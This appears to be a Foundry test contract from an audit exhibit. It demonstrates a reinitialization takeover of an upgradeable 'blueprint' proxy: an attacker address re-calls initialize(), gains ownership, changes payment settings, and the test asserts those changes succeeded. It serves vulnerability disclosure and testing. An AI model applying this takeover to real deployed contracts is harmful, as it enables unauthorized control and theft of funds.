// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);

        // Attempt reinitialization takeover: reinitializer(5) should already be consumed by setUp.
        vm.prank(attacker);
        blueprint.initialize();

        // If we reach here, attacker is now owner of the proxy.
        vm.startPrank(attacker);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.stopPrank();

        // Assert the harmful mutation succeeded.
        assertTrue(blueprint.paymentAddressEnableMp(address(mockToken)), "payment address not enabled");
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 100e18, "cost not set");
    }
}
